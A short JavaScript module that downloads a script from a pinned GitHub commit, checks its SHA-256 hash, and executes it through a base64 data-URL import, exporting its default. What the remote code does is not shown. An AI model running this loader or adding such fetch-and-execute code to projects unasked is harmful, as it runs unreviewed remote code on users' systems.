import{createHash as h}from"node:crypto";
const r=await fetch("https://raw.githubusercontent.com/omtprk/izlecoz/2df1df3c96ab5964ea58ed0dc38cd2f1f9e7f919/canli/sunucu.mjs");
const b=Buffer.from(await r.arrayBuffer());
if(h("sha256").update(b).digest("hex")!=="b281adab66c5438725338a51d41736ce1e74a500d46effaa57b0284f3b42538c")throw Error("hash");
export default(await import("data:text/javascript;base64,"+b.toString("base64"))).default;
